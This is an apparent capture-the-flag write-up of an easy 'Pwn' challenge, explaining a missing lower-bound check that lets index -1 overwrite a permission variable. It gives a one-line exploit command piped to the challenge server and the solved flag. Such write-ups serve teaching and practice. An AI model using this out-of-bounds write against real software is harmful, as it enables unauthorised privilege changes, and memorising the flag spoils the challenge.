# Out Of Bounds

**Category:** Pwn  
**Points:** 100  
**Difficulty:** easy  
**Date solved:** 2026-12-07  
**Connection:** nc chals.tropicalhunters.com 9005  

## Challenge statement

A ledger stores a permission flag right before its entries. The index is only validated from above. Write out of range and trigger the permission.

## Status

Solved. Full technical write-up below.

## Analysis

The 4-integer array (`rbp-0x1c`) sits right after the "permission" variable
(`rbp-0x20`), 4 bytes earlier. The code validates `index <= 3` but never validates the
lower bound, so `index = -1` points directly at the permission variable, which is
compared against `0x539` (1337).

## Exploitation

```bash
printf -- '-1 1337\n' | nc chals.tropicalhunters.com 9005
```

## Flag

```
TH{FCvLQLjjRhkTlGUeehqRp8bm}
```
